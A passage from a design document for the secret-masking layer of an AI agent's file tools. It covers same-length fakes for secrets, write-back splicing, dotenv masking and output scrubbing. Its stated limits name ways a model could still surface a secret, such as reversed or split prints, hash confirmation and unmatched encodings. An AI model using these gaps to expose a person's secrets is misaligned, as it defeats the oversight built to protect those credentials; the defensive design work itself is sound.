derived from a keyed hash over the secret's NAME and never over its value, tagged as a placeholder; a write to P that
contains a fake is spliced like a marker, and a fake written anywhere else stays a fake. The coordinator's calls under
the two rulings (D1 to D10, 2026-11-29) are written in below.

**What is built, and what is not.** BUILT: the read, where every reader of an attachment's bytes shows the session's
fakes (`RangedReader.read`, so Python's `/files` mount, and code's `ml.dereference` of an attached file, `derefWhole`,
which reads under the run's session), and the offscreen document as holder, which is every write into `/files/agent/`
today: Python's mount at a file's close, and a rename. NOT BUILT: `ml.fs`'s write members (they are EROFS until slice
3, and get the splice unchanged when they land, since they commit through the same reader), and the host as holder (it
waits on the change that wires the mount's whole-file read and write, `fetchWhole`/`storeWhole`, which have no caller
yet). A program's own write is not mediated and never will be (Shane, 2026-11-29, rejecting a refusal of a shell write
that carries a marker): what it writes is what lands, and the model is told to edit a file in place or write it through
`ml.fs`.

**The defect they rule out.** A model reads a file that holds a secret, edits another line and writes the file back.
What it read was the marker or the mask, so what it writes destroys the secret in the file. After the rulings the
round trip leaves the secret's bytes as they were, and the model has still never read them.

**Why this opens nothing.** The restored bytes come out of P and go into P, in one write. The value reaches no path
that did not hold it, and every read of P is scrubbed after the write as before. What the model gains is the power to
MOVE a value inside its own file. That is the residual: a file that a program runs or reads can be rewritten so the
program prints the value changed (reversed, split), which the scrub does not match. A model with an approved write to
that file could already write a program that reads the file and does the same, so the residual is the scrub's existing
one ("a value changed before it is shown"), with no new reader.

**The forms, in a stable order (D3).** A session's forms are listed in an order a newcomer never moves an older name
in: the config's fields in a fixed order (the server, the prices, the API key, the model filter: slugs
`window-ml-server`, `window-ml-prices`, `window-ml-api-key`, `window-ml-model-filter`), each field's forms from the
current config first and then from each replaced one (`secretFieldsOf`, `secretFieldsNow`); then the registry's entries
in their stored order (an add appends), each with its value's forms in `valueForms` order. A form already listed is not
listed again, and a form's index counts every form of its name, so a duplicate dropped moves no other fake
(`namedForms`, `src/secret-fake.ts`). A config field changed mid-session gets new fakes for its new forms, and the
replaced value's forms move to later indices, so their fakes change too: a fake of the replaced value read before the
change is dead and lands as written (ruling 101's rule for a dead fake). The current value's fake does not depend on
what the worker remembers, so it survives an eviction. Other fields' fakes do not move.

**An occurrence (D5).** The rule is local, so a read of any range agrees with a read of the whole file once the range
is widened by twice the longest form less one byte on each side. Over P's RAW BYTES, every match of every form is
found; then (a) a match wholly inside a longer one is dropped, and of two matches on the SAME span the one of the form
earlier in the order is kept; (b) a remaining match that partly overlaps another remaining match is not an occurrence;
(c) every other remaining match is an occurrence. So nested forms (a URL, its `host:port`, its host) give one
occurrence, the longest. The GitHub token pattern of `secret-mask.ts` has no name and is never an occurrence. A form
shorter than 8 bytes has no fake.

**The fake (ruling 101).**

- *Shape.* For a form of `L` bytes (UTF-8), the fake is `L` ASCII bytes: the tag `RDCT`, then `L - 4` characters of
  `[A-Za-z0-9]`. The registry's shortest value is 8 characters (`REGISTRY_MIN_VALUE`), so a fake has at least 4
  derived characters. The alphabet makes a fake inert inside any quoted context (JSON, a shell word, a `.env` line, a
  URL).
- *Derivation.* HMAC-SHA256 under the session's fake key over (the name, the form's index among that name's forms,
  `L`, a counter starting at 0, a block index), each byte below 248 taken modulo 62 and the rest skipped, so the
  characters are uniform. The value is not an input, its length aside: a fake says which occurrences are the same
  secret and nothing else. A config secret uses its field's slug as the name (D4).
- *Distinct by construction.* At `L` = 8 the derived part has about 23.8 bits, so the birthday bound is not relied on:
  the worker derives a session's fakes in the stable order, and a fake equal to, inside or around an earlier fake or
  any form, letters in any case, is derived again with the counter raised.
- *The key.* The session's key is HMAC-SHA256 of the session's hash under one master key of 32 random bytes the worker
  makes once and keeps in `chrome.storage.local` (`ml_fake_key`, declared `secrets.fake-key` with audience `never`, a
  backup entry `never`). The master key never reaches a turn, an export, a backup, the run log, an error's text or
  anything the model reads; it does not sync. Without it (a new profile, a restore, the extension's storage cleared) a
  session's older fakes are dead: one written to a file stays as written. That is stated to nobody, since nothing can
  tell a dead fake from text. A session's forms with their fakes are a worker cache, dropped on any change of the
  registry or a secret setting.
- *What the reader shows.* An occurrence's bytes are replaced by its form's fake; a read that cuts through an
  occurrence gets the matching slice of the fake, so two reads of one range agree and a file's size and offsets stay
  true, as under the mask. Every other match (a partial overlap, a GitHub token, a form under 8 bytes) is `*` at the
  same length, as today. A case-insensitive form has one fake, whatever case the file holds.
- *Who knows what (D9).* The worker answers `FILES_SECRET_FORMS` for one named session with each form's `find`, `ci`,
  `put`, `name`, `index`, `fake` and `marker`, for the offscreen document only, as before; a message naming no session
  gets nothing. The model is not told the name on this path: a tool result that carries a fake carries no marker for
  it, since the fake is not the value.
- *What the model is told.* What `RDCT…` is, and that writing it back to the file it was read from keeps the secret, is
  to be in the API docs' Secrets section: NOT BUILT, the small-fixes lane's later PR, with the restore's scope: Python's
  mount at a file's close and a rename onto the file; not `ml.fs` until its writes land, not an `ml.sh` program, not a
  host file.

**The splice.** A MEDIATED write is one whose bytes the extension hands to the holder of P as P's new content.

- *What is spliced.* In the new content, each fake of the session, and each `[REDACTED:<NAME>]` marker of a name whose
  marker restores, is a SLOT. Only the `[REDACTED:<NAME>]` shape restores (D4): registry names and
  `[REDACTED:window-ml-api-key]`; `[server]`, `[price service]` and `[model filter]` stay literal. The k-th slot of a
  fake, counted from the start of the content, takes the bytes of the k-th occurrence of that fake's form in the
  current P. The k-th marker of a name takes the bytes of the k-th occurrence of any of that name's forms, by offset.
  So the file's own spelling (an escaped or encoded form) is restored exactly. A fake keeps the content's length; a
  marker changes it.
- *No occurrence.* A slot whose form, or name, has no occurrence in the current P stays literal: P does not hold the
  value, which is ruling 100's condition. A P that does not exist holds nothing.
- *More slots than occurrences (D10).* NOT RULED, open with Shane. Built as the coordinator's default, one branch in
  the code: a slot past the last occurrence takes the FIRST occurrence's bytes, since the file already holds the value.
  The other reading (the ledger's holder, flaky-ci) refuses the write.
- *The offscreen document as holder (D1).* The splice is made at the commit, over each whole written file. IndexedDB
  ends a transaction that awaits anything but its own requests, so P's bytes cannot be read inside the store's commit:
  the reader reads P's stored bytes and version BEFORE the transaction, splices outside it, and puts the result with
  `ifVersion`, which the store checks inside the transaction. P changed in between (another channel's commit) is read
  and spliced once more; a second change fails the commit with EAGAIN and P is as it was. A Python `close()` then
  raises `BlockingIOError` (EAGAIN), and the file is not written. A write that carries no slot reads nothing of P.
- *A rename onto P (D6).* Python's mount commits each file at its own close, so the atomic-save pattern (write `tmp`,
  `os.replace(tmp, P)`) would splice against `tmp`, which holds nothing, and then replace P with the fake. So a rename
  of a file onto a P whose bytes it can restore is a mediated write: the source's content is spliced against P, stored
  as P (with `ifVersion`), and the source is unlinked, in one commit. A rename that restores nothing moves the node.
- *What a slot reads (D7).* P as stored before the transaction. A transaction that renames onto P and then writes P
  splices against P's bytes from before it. Python's transactions hold one file each, so this binds only once `ml.fs`
  writes land.
- *The host as holder.* NOT BUILT (see above); the wire shape is agreed with the host lane (2026-11-29). No registered
  value crosses from the worker to the host. The worker reads P with `fetchWhole` at a basis that carries `sha256` (the
  hash of the bytes it read), finds the occurrences, and writes with `storeWhole` with that basis: the content with its
  slots left in, and on the commit `commit { id, splice: { parts } }`, one part per restored slot, `{ at, drop, from,
  take }` ("the `drop` bytes at `at` of the sent content are replaced by the `take` bytes at `from` of the current P"),
  in raw-byte offsets, sorted by `at` and not overlapping. The host reads P once into memory through the held parent (no
  symlink followed), checks the basis and its hash over that buffer, splices from the same buffer and renames the result
  over P; a change answers `ChangedSinceJudged`, and the worker reads again and retries once, then refuses. A P with
  another name (a hard link, `st_nlink` > 1) is refused as `HardLinked` at `store` or at the commit, with no retry,
  since reading P again cannot change its link count; the file is unchanged. The host declares `hello.splice = { max }`
  (1 MiB; null over the hub, where there are no mounts). A malformed `splice` (unsorted or overlapping parts, a part out
  of range of the sent content or of P, more than 4096 parts, a `splice` on a put's commit or on a store of a new file)
  answers `BadRequest`, writes nothing and drops the store, since it is the client's defect and not a race to retry. A P
  over `max` (its basis carries no hash) and a landed file over the store's cap answer `EFBIG` with `size` and `cap`. A
  splice sent before all the store's bytes arrived is refused and the store stays open, so the rest can arrive and the
  same store commit. `commit`'s `size` and `sha256` describe the bytes that LANDED; the worker does not compare them
  with what it sent. Only a store's commit takes a splice: a `put` targets a root path the worker cannot read. The host
  PR carries `@host-compat`. The worker's half is NOT BUILT and held (the coordinator, 2026-11-29) until its consumer is
  ruled (a cell's host mount, or `ml.fs` over a mount), since the consumer decides its shape. The plan is two entry
  points beside `fetchWhole`/`storeWhole` (`src/shell/mount-judge.ts`): a read of P whole, masked with the session's
  fakes, and a write that finds the slots, stores plainly when there are none, when P is new or when no slot has an
  occurrence, and otherwise reads P at the judged basis, builds the parts and commits them, refusing BEFORE `store` when
  the host cannot (the next item). A `HardLinked` refusal reads "the file has another name (a hard link); it was not
  written".
- *A host that cannot.* When a write to a host P has a slot with an occurrence and `hello.splice` is null, or P is over
  its `max`, the write is REFUSED by the worker before `store`, with a reason that names the cause ("this file holds a
  redacted value; update the process host to write it back" or "the file is too large to check"). It is never written
  with the slot literal, which would be the defect. A write with no slot, or whose slots have no occurrence, is
  unchanged on every host.

**What is recorded.** The run log's record at the crossing stays as it is. A splice adds one record (`secret` /
`write-restored`) with the path as `/files` lists it, the count restored, the names with their counts (`NAME:k`) and
how many slots stayed literal; a refusal adds `secret` / `write-refused` with the cause (`changed`). Neither carries an
offset, a length, a fake or a value, and the config's secrets are counted under their slug. The tool's result to the
model and both exports keep the content as the model wrote it, with the marker or the fake.

**A hash of the file is a hash of its real bytes** (Shane, 2026-11-29, in the coordinator's session: "I think blocking
the real hash makes the agent less useful for general tasks. I think users are responsible for not using stupid
secrets."). A hash of a file that holds a registered value (a host's `stat` or `fetch` basis, a `commit`'s landed
`sha256`, an attachment's) is of the real bytes, and may reach the model and the exports as any file's hash does. With
the rest of the file known it confirms a guessed value, so a short or guessable secret is not protected by the scrub: a
stated limit, not a defect.

**What the restore covers today.** Besides `/files` bytes, a cell reads some inputs RAW, and those values are not fakes:
`ml.table` of a page table, a Sheet or a fetch-cache URL; a hoisted table; a stored-whole `@tool:` table;
`ml.dereference` of a stored whole TEXT (a `@tool:` pointer, not an attached file); and the strings of `ml.ps` and
`ml.info` (e4's probe table, rows 4 and 8). A value a cell got that way and wrote to P lands as the value: it is the
model holding the value, not a fake, and nothing is restored or refused. RULING 133 (Shane, 2026-11-29) masks every
worker-served input to a cell with this fake (`sessionFakeForms`, `fakeSecretText`) before code sees it; when it is
built these paths are gone from this list.

**Not caught, stated.** A fake or a marker the model changed (cut, re-cased, re-encoded) is text and stays as written.
A marker of a `mask` entry (ruling 32, hash-only) would be restored like any other, since the bytes come from P (ruling
32, not built: every registry entry holds its value today). A value that only a shape detector matched (the GitHub
token pattern, ruling 39's detectors) has no name: it reads as `*`, and writing the `*` back destroys it in the file,
as today. A registry entry removed can let a later name's fake fall back to a lower counter, which needs a collision
at derivation (about 2^-23.8 per pair at `L` = 8): that name's earlier fakes are then dead. Outside a rename onto P,
the file's own atomic-save variants restore nothing: unlink then rename, renaming a directory that holds the source,
and a copy through a third path.

**Rows.** Each is a test; the red team's are its own commits.

1. Round trip in the store: a file with a registered value is read through the mount, one other line is changed, the
   file is written and closed; the stored bytes hold the value at its old spelling, and a read shows the fake.
2. The same with a `[REDACTED:<NAME>]` marker in place of the fake. Through `ml.fs`: NOT BUILT (its writes are EROFS).
3. A fake, and a marker, written to a file that does not hold the value stay literal.
4. The same fake at every read of one session; a different fake in another session; no fake equal to, inside or around
   another or a form (enumerated over 200 values at `L` = 8, not sampled); a form added later moves no earlier fake.
5. A read through any window widened by the overlap equals the whole file's read.
6. Two forms that partly overlap in P: neither is an occurrence and every byte of both reads `*`; a form that overlaps
   itself (`abab…`) the same. Two forms on the same span: the earlier in the order is the occurrence.
7. NOT BUILT (the host): P changed between the read and the write answers `ChangedSinceJudged`, the retry succeeds, a
   second change refuses; no message from the worker to the host carries a registered value (asserted on the wire).
8. NOT BUILT (the host): a host without `splice`, and a P over its `max`, refuse with the reason; the file is unchanged.
9. Upgrade: a file written under the `*` mask, read by the new reader, shows `*` runs as text and nothing is spliced
   into them.
10. Nothing of the master key, a fake's derivation input or a value in the run log, the export, the backup or an
    error's text.
11. The store: P changed once under the splice lands the re-spliced content; changed twice is EAGAIN, P unchanged, and
    a `write-refused` record.
12. A rename of a file holding a fake onto P restores; onto any other path it moves the fake.
13. `FILES_SECRET_FORMS` gives a fake to the offscreen document alone, and to no message that names no session.

The red team's properties are the wire assertion of row 7, the "only into P" property (no slot ever takes bytes from a
file other than the one it is written to, a renamed or symlinked P included, resolved by the holder), and that a
page-started caller reaches none of it.

### A masked file: its name and keys are read, its values are not (ruling 113)

**The ruling** (Shane, 2026-11-24, in the coordinator's session: "Your 6 point list is fine", with "Your writes has to
handle python `open` etc"). A file can be in a third state between hidden and shown: MASKED. It is the default for
dotenv files. The six points, as confirmed:

1. **Reads.** The model's own reads (`ml.fs`, Python's mount, a described tool such as `cat` or `grep`) get the file
   with each value replaced by a fake of the same length, derived from the key's name and a session key and never from
   the value.
2. **Allowed programs.** A program the person allowed for the file, by policy or on a card, reads the real bytes. What
   it prints is scrubbed before the model sees it. It does not ask at each run.
3. **Writes.** A write lands only through code the extension or the host owns: `ml.fs`, `ml.sh.put` and `stdoutTo`,
   and Python's `open` and everything built on it, through the mount. A written fake puts the real value back in its
   place. To every other program the file is read-only, so nothing is merged back from a program's own write.
4. **Registration.** Reading a masked file registers its values of 8 or more characters for the scrub, but for a list
   of common settings. The person can switch this off for a file. Registering a value by hand stays the main route.
5. **A hash pin.** A policy that allows a program can pin it by hash. A changed pinned file changes the pin only with
   the person's approval.
6. **No backup by the host.** A file that must not change is made read-only by a policy or by the operating system.

The rest of this section is the coordinator's calls under the ruling, each surfaced to Shane. Nothing here is built.
It builds on rulings 100 and 101 (the section above), which already rule the fake and the write-back for a REGISTERED
value; this section extends both to a value nobody registered, by reading the file's own grammar. AMENDED 2026-11-24
after the files-host lane read it against window-ml-host main (9f99501) and window-ml-host#58: sixteen sentences about
the host were wrong or incomplete, and the host paragraphs below are the corrected ones.

**What it is for.** The person's project has a `.env`. The model should know it is there, read which keys it has, add
a key that is no secret, and start the person's web server, which loads the real values. The model should never read a
value. The danger point is the transcript: a value that enters it is sent again with every later request (the mlbox
incident, 2026-10-17: four live keys printed once, resent about 540 times, one abused a month later). A model that is
not hostile and prints a config by accident is the case this must cover in full. A hostile model is covered up to the
limits stated at the end.

**The three states.**

| State | Name listed | The model's own read | A mediated write | A program not allowed for it | A program allowed for it |
| --- | --- | --- | --- | --- | --- |
| shown | yes | the bytes, registered values scrubbed | lands | reads and writes | the same |
| masked | yes | keys as written, each value replaced | lands, real values put back | reads the masked copy or is refused; never writes | reads the real file, and writes it in place |
| hidden | yes | refused | refused | refused | not offered: a `show` or a `mask` is the way |

**The entry.** `mask <pattern>` is a third effect of the `files` consumer, beside `hide` and `show`
([`POLICIES.md`](POLICIES.md), "Hiding files"), with the same patterns, scopes, origins and layer rule. Within a
layer, on a tie, the order is `hide`, then `mask`, then `show`. `default:dotenv` becomes a `mask` entry; the other
three defaults stay `hide` (the three credential files hold a value with no key beside it worth reading, and a key
file has no grammar). Adding a `mask` over a `hide` widens, and is confirmed like a `show`; adding one over a shown
file narrows. A `hide` on a dotenv file still hides it whole.

**The grammar is dotenv, and there is one masker.** Version 1 reads one grammar: a line is blank, a comment, or
`KEY=VALUE` with an optional `export`, the value bare, single-quoted or double-quoted, a double-quoted value possibly
running over lines. A `mask` entry on any file is read with it. A line the grammar cannot read is masked WHOLE, its key
included, so an unknown shape fails closed. Its fake is ruling 101's shape at the line's length in bytes, its newline
excluded, derived with the line's ordinal among the file's unparseable lines (`#1`, `#2`, and so on) as the name, since
it has no key; a line of 1 to 7 bytes is `*` at its length. The masker is one Rust crate built native for the host and
to WebAssembly for the extension's reader (as window-ml-host#57 does for the describer), so both mask the same bytes; a
shared vector file pins them. JSON, YAML and TOML are not read in this version: a `mask` on one masks every line, which
is `hide` with the line count showing.

**What a read shows.**

- *Keys, comments, quotes and layout* are as written. A comment is not parsed for values: a secret pasted into a
  comment is read, a stated limit.
- *A value of 8 or more bytes* is replaced by its fake: ruling 101's shape (`RDCT`, then `[A-Za-z0-9]` to the value's
  length) and derivation, with the name `<KEY>` and the session's fake key. The quotes stay; the fake is what is between
  them. Two files with the same key and length show the same fake, which says nothing, since no value is an input.
  Ruling 101's re-derivation applies: a masked fake equal to, inside or around another of the session's fakes or a
  registered value's form is derived again with the counter raised. The host derives the masked copy's fakes with the
  same key, but no registered value reaches it, so on the host the check covers the call's masked fakes and values only,
  and a masked fake equal to a registered value's form (about 2^-23.8 a pair at 8 bytes) is a stated limit there.
- *A value of 1 to 7 bytes* is `*` at its length. *An empty value* is empty. The mask is total: `PORT=3000` reads
  `PORT=****`. A person who wants a file's settings read marks the file `show` and registers its secrets; a per-key
  `show` is not designed.
- *Sizes and offsets hold*, as under ruling 101: a ranged read that cuts a value gets the matching slice.
- *The same bytes for every reader of the masked copy*: `ml.fs`, Python's mount, the file browser's content view, an
  `@file:` reference, and a described tool run by the host.

**The write-back, by key.** A mediated write is the one of rulings 100 and 101: an `ml.fs` write member, a Python file's
close, and a mount's `store`, `write` and `commit` on the host (not `put`, which targets a root path the worker cannot
read: AMENDED 2026-11-29, as ruling 100's host half was built, window-ml-host#61). For a masked file the splice is by
KEY, not by occurrence of a form. The new content is read with the grammar. For the k-th line of a key `K`, the current
file's k-th value of `K` is restored when the written value is a well-formed fake of `K` at the written value's own
length, or a run of 1 to 7 `*`. Well-formed means ruling 101's derivation for `K` at that length, counter 0 upward, to
the first counter its collision check accepts, the same walk the read made; nothing is kept between the read and the
write, and a fake from before a registry change that moved the counter is dead, as ruling 101 states. A dead fake
written back (the shape `RDCT…` at the value's length, but not one the walk derives now) is text and lands as written,
ruling 101's rule for a dead fake. The test is on the written value alone, never "equal to what a read shows now": the
person may have changed the value, and its length, between the model's read and its write, and a stale fake must still
restore the person's new value instead of landing over it. `K` is in the derivation, so a fake moved to another key
lands as a fake. Any other value lands as written: that is the model setting a key, which the write's own policy judged.
A key not in the new content is removed; a new key lands. A written line that does not parse is restored by the ordinal
its fake derives to, not by its position: the holder derives the current file's whole-line fakes once, as a read does,
and a written line equal to the fake of `#j` restores the current file's j-th unparseable line wherever it sits in the
new content. A line copied twice restores the same bytes twice, from the same file. So a line inserted or deleted above
moves no other line's restore, which matters because a `mask` on a JSON, YAML or TOML file makes every line a `#k` fake.
A written `RDCT…` line equal to no current fake is a dead fake and lands as written, as ruling 101 states. Two stated
limits: a line the person changed in length between the model's read and its write no longer has the fake the model
holds, so that stale fake lands as written over the person's line; and a run of 1 to 7 `*` carries no ordinal, so it
restores by position, the k-th unparseable line of the new content taking the current file's k-th, and a line inserted
or deleted above it shifts it. Any other line that does not parse lands as written. A k past the file's last `K` takes
the first `K`'s value, the default of ruling 100's open point. Bytes are restored only into the file they came from,
resolved by the holder: a fake written to any other path stays a fake, so a copy of a masked file made from a read, to a
path no mask decides, is a file of fakes. A fake read from file B is the same as file A's at the same key and length, so
writing it into A restores A's value, from A: no value crosses between files. A value of 1 to 7 `*` meant literally
restores the current value, whatever its length: a stated limit.

- *The offscreen document as holder* splices inside the store's commit, as under rulings 100 and 101.
- *The host as holder* splices at the store's `commit`, not at `store`: `store` only resolves the target, judges its
  basis and holds the parent directory, and the bytes arrive in `write` chunks. At `commit` the host reads the current
  file through the held parent descriptor (no symlink followed), splices, and renames the result over it, as ruling
  100's splice does (window-ml-host PROTOCOL.md, "The splice"). A file changed between `store` and `commit` is not
  spliced: the commit is refused as `ChangedSinceJudged` (row 14). A read at `store` would race the person's own edit.
  No value crosses to the worker.
- *The protocol change.* `store` does not refuse a dotenv target: `stat` reports it `secret: true` and the worker's
  judge asks on it (`judgeMount`, "the name looks like a secret"). A by-key write says so (`mask: true` on the `store`),
  and the host accepts the flag only when a `mask` entry of that `store` decides the target. A `store` to a target a
  `mask` entry of that store decides, sent without `mask: true`, is refused by the host (`BadRequest`), and the worker
  always sets the flag for such a target: a by-key write already lands as written any content that holds no fake, so
  nothing needs a plain store there, and one would land the fakes once the person answered the ask. A dotenv name no
  `mask` decides keeps the plain store behind `judgeMount`'s ask. The host declares `mask` in `hello`.
- *What the commit keeps.* The by-key commit keeps the target's mode, and its owner where it can; a plain commit's
  mode (0666 less the umask) would turn a 0600 `.env` world-readable. Extended attributes and ACLs are copied where
  the platform allows. A hard link to the file is broken by the rename, as for any commit. `commit`'s `size` and
  `sha256` describe the bytes that LANDED, which differ from the bytes sent; the worker does not compare them with
  what it sent.
- *A policy may allow the overwrite (RULING 115, Shane, 2026-11-24, in the coordinator's session: "This call is fine").*
  A by-key write is to an existing file, and today an existing file always asks, whatever a policy allows (`decidePut`,
  [shell.md](../dev/shell.md)), so every edit of a masked `.env` on a host root would raise a card that becomes a
  click-through. For a by-key write to a path a `mask` entry decides, and for nothing else, an `allow` policy of the
  write's consumer may answer the ask, and the worker then sends `replace: true` on its word. AMENDED 2026-11-29: the
  by-key write is a mount `store`, whose ask on a dotenv name is `judgeMount`'s `secret` row, not `decidePut`'s; the
  same `allow` answers that row for a by-key write to a masked path and for nothing else, and `store` needs no
  `replace`, since its judged basis already names the file it replaces. The reason it is safe to free: the splice can
  only add, change or remove keys, and exposes no value. With no such policy the write asks, as before. Every other
  overwrite of an existing file keeps asking whatever a policy allows. The card of the first such write offers the
  policy ("always allow edits to this masked file"), scoped to the session by default.
- *The fake key.* The session's fake key goes to the host on a `store` (for the write-back) and on a `spawn` (for the
  masked copy). It is no secret of the person's: a fake has no value as input, and a restore is bound to the file and
  the key's name. Over the hub a `store` is refused (reason `scope`), so there is no by-key write over the hub; a
  relayed `spawn` carries the key sealed. So the fake key does reach a host on both transports.
- *`stdoutTo` is not a mediated write.* It is not built. When it is, the host redirects the program's output to the
  file itself, nothing crosses `put`, and a masked target is refused.

**What a program reads.**

| Program | macOS (Seatbelt) | Linux (bubblewrap) |
| --- | --- | --- |
| A described call that NAMES the file in an operand its manifest marks as a path (`cat .env`, `grep KEY .env`) | the host writes the masked copy to a private directory, under a name the dotenv denies do not match, and rewrites the operand to it | the masked copy is bound read-only over the path |
| A call with no manifest, a path inside a flag the manifest does not split (`--env-file=.env`), or a program that walks to the file | read refused (EPERM), as a hidden file is today: Seatbelt cannot substitute bytes | reads the masked copy, bound when the call starts |
| Any write by a program not allowed for the file | denied | fails (EROFS; EBUSY for a rename over it or a remove, since the path is a mount point) |
| A program allowed for the file | reads the real file and writes it IN PLACE | the same |

The masked copy is made when the call starts and removed when it ends. The deny is by name, independent of the rewrite
table: a spelling that resolves to the masked file and is not in the table (another case on a case-insensitive volume, a
`..` route) meets the deny alone and fails closed.

- *The rewritten operand shows.* On macOS `grep KEY .env other` prints the copy's path as the file's name, and a
  program that branches on the basename sees another name. Stated, not repaired.
- *An allowed program's writes.* The default holds deny writes too (Seatbelt's `file-write*` on the dotenv names; on
  Linux a read-only bind, and Landlock). An allowed program's call is exempted from them for the files its entry names,
  for writing their content in place and for nothing else: unlink, rename and link stay denied. Seatbelt splits these
  (measured by the files-host lane, 2026-11-29, Darwin 25.6: under a `file-write*` deny with a `file-write-data` allow
  on the file, a write in place, an append and a truncate run, and an unlink, a rename away, a rename over it, a hard
  link, a `chmod` and setting its times are denied). On Linux the real file is bound read-write over itself, a mount
  point, so a write in place lands and a rename over it or a remove fails with EBUSY and a link with EXDEV (not measured
  yet; a row of slice 3). A writer that makes a temporary file and renames it over the original fails at a root's top
  under `write: "roots"`, where names directly under a root cannot be created, removed or renamed, and on macOS at any
  depth when the temporary file's name is itself a dotenv name (`.env.tmp`, an editor's `.env.swp`). That is a stated
  limit of this version.
- *Finding the files: one walk per root.* `default:dotenv` as a `mask` needs a pattern kind the hide list lacks, a
  BASENAME at any depth under a root (a hide pattern is absolute, with a fixed number of segments and no `**`). The
  host walks each root once per call for all such entries together, not once per entry, without following symlinks.
  Both platforms walk: Linux to bind the copies, and both to read the values the scrub holds. The found set is cached
  per directory, keyed by the directory's device, inode and CHANGE time, so an unchanged directory costs one `stat`;
  that keeps the second walk at `start` (window-ml-host#58) cheap. The modification time is not the key: a program in
  the call can set it back after adding a file, and no program can set the change time; the inode catches a directory
  replaced by a rename. No directory is skipped by name: a `node_modules` or `.git` left out would be where a planted
  `.env` goes. On macOS a basename `mask` other than the built-in dotenv names needs its own Seatbelt deny, which is
  new profile code in slice 3.
- *The walk's bound is entries, not matches.* The cap is 1,000,000 directory entries a root for this walk (the hide
  list's is 100,000 an entry, which a `node_modules` passes). The files-host lane's measurement, warm, macOS, in
  Python: 24,186 entries in 30 ms; 1,927,407 entries (a folder of every clone) in 12.7 s, about 0.65 s per 100,000.
  Past the cap, on Linux the spawn fails naming the root and the count, since nothing else holds the files; on macOS
  the call runs with every masked file treated as hidden for that call (the name denies need no walk), no allowed-
  program entry honoured, and the scrub holding what the walk found, and the run log records it. The remedy on both is a
  narrower root.
- *The bound on found files* is 256 a call, counted apart from the hide list's 256 matches, since on Linux each costs
  a bind. Past it the outcome is the entry cap's: the Linux spawn fails naming the root and the count, and the macOS
  call runs with the masked files hidden.
- *A file made after the call starts*, or renamed over the path, is not covered for that call (the hide list's stated
  limit). `host-plain` is bound by nothing, as today.

**An allowed program.** The entry is a `show` scoped to a call: `show <pattern> for <program>`, where `<program>` is the
resolved executable and, when the person pins it, a list of files with their SHA-256 (the script, a lock file, whatever
the card listed). The model proposes it on a card that says "let `<program>` read the real `<file>`", or the person
writes it. With it, a call of that program reads the real file and may write it in place, and does not ask on its
account. Nothing else changes for the call: its own policy still judges whether it runs. A call that adds an environment
variable outside SHELL.md's FREE list does not get the `show`: it asks. SHELL.md's REFUSED list (`LD_*`, `DYLD_*`,
`NODE_OPTIONS`, `PYTHONSTARTUP` and their kind) never runs, approved or not.

- *An interpreter.* A `show` for an interpreter (`python3`, `node`, `bash` and their kind) with no pinned script list is
  allowed only with a card line saying it is a `show` on the model's own code: the model writes what the interpreter
  runs.

- *The pin.* The host hashes each pinned file when the call starts. A file changed since the hash the person allowed
  makes the call ASK, on a card that names the file, shows its hash before and after and whether a mediated write of
  this session changed it, and offers "allow and update the pin". macOS has no `fexecve`, so the host cannot run the
  bytes it hashed: the pinned files are write-denied to the call's own sandbox for the call, and a change by another
  process between the hash and the program's read is a stated residual. No `allow` policy answers that ask, and nothing
  but the person's approval moves a pin: a pin the model could move by editing the file would be no mitigation. A
  mediated write to a pinned file is not itself gated on the pin's account.
- *Unpinned* is permitted and is the person's choice; the card says in one line that the model can then change what
  the program does with the values.

**The scrub of what a program prints.**

- *By the host, for every call.* When a call starts, the host holds the values of the masked files its walk found under
  the call's roots, those of 8 or more bytes but for the common-settings list, in memory for that call. The call's
  output is scrubbed as it is WRITTEN to the host's store, by the masker crate, in the registry's forms (as written,
  JSON, percent, base64, shell). It catches a direct print in those forms; any other encoding, or a value inside a
  larger encoded envelope, passes. A match reads `[REDACTED:<KEY>]`, naming the dotenv key, which is not secret. This
  covers the allowed program and every other program alike: a `docker inspect` that prints the same value is scrubbed
  though it never opened the file. No value leaves the host for this.
- *Every channel, by enumeration:* stdout, stderr, each pipe stage's stderr, a head, a later `read` range, `peek`, and
  the `diff` body. The `diff` shows a changed file's content before and after, so it also WITHHOLDS every path a
  `mask` decides, as it withholds a secret-looking name today, and the blob rule that catches `cp .env notes.txt`
  extends to masked paths. A value an allowed program writes during the call (a rotated key) was not held at the start
  and is not scrubbed from that call's output: a stated limit, which the withheld `diff` narrows.
- *At write time, with a holdback.* The scrub keeps back the longest form's length less one byte, so a value split
  across two chunks is caught. The holdback is per stream: a value split across stdout and stderr is not matched, a
  stated limit. A scrub at `read` time would miss a value cut by a range's edge, and two overlapping ranges would
  disagree. What follows: `done`'s `size` and `sha256` describe the scrubbed stream and `read` offsets index it;
  `outputCap` counts raw bytes, the kept part is scrubbed, and a partial match at the cut is dropped, never shown;
  `peek` trails the program by up to the holdback.
- *What it costs* (the files-host lane's measurement, 2026-11-24: aho-corasick 1.1.5, one thread, an Apple M5 Pro, 256
  MiB inputs, a value straddling every chunk boundary caught, chunked output identical to one pass). With 256 values
  (1,088 patterns, the longest 158 bytes) an explicit DFA scrubs about 700 MiB/s with no match and about 280 MiB/s
  with a match every 4 KiB; its heap is 39 MiB and it builds in 32 ms. Only kept bytes are scrubbed, so the worst case
  at the default 64 MiB `outputCap` is about 0.23 s of one core. The automaton is built once a call, as a DFA by name:
  the library's automatic choice falls to an NFA past about 100 patterns, three to four times slower. `peek`'s lag is
  the holdback, up to about 360 bytes for a 120-byte value whose percent form is long. The holdback is flushed only at
  the end of the stream, never on a timer, since a timed flush on a stalled stream lets a split value through.
- *The values in the host's memory* are kept out of a crash dump for the whole process, not by region: the automaton's
  tables encode the values and live in the ordinary heap. On Linux `prctl(PR_SET_DUMPABLE, 0)`, which also blocks
  same-user `ptrace` and `/proc/<pid>/mem` and resets at `execve`, so a spawned program is unaffected (the host's own
  uses of `/proc/self` are checked, since they become root-owned). On macOS `RLIMIT_CORE` 0, restored in the child
  before `exec`, so the person's programs keep their core files. The held values are zeroed at `done`; the automaton's
  heap is freed and not zeroed. A dump taken from outside by a debugger is not prevented on macOS: a stated limit.
- *By the reader, for the browser's copy.* A masked file in the browser's copy of a session's files is parsed by the
  `/files` reader, and its values become `session` entries of the registry ("A masked answer" defines the origin):
  kept in `chrome.storage.session`, gone with the session, never in Settings, a backup or an export. They have their
  own bound, 256 values a session, apart from the registry's 64; at the bound nothing held is dropped and the file
  reads as hidden, with the reason.
- *The crossing that is not in the first build.* The host's values would also catch the same secret in a web page or a
